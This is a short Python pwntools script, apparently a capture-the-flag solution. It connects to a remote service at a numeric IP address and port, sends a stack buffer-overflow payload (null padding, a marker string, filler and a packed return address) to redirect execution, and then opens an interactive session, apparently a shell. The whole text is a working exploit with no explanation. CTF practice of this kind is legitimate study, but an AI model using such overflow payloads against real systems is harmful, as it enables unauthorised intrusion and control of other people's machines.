from pwn import *
# p=process('./src/pwn')
p=remote('115.231.235.113',30213)
pay=b'\x00'*0x38+b'kale'+b'a'*12+p64(0x4011FE)
p.send(pay)
p.interactive()

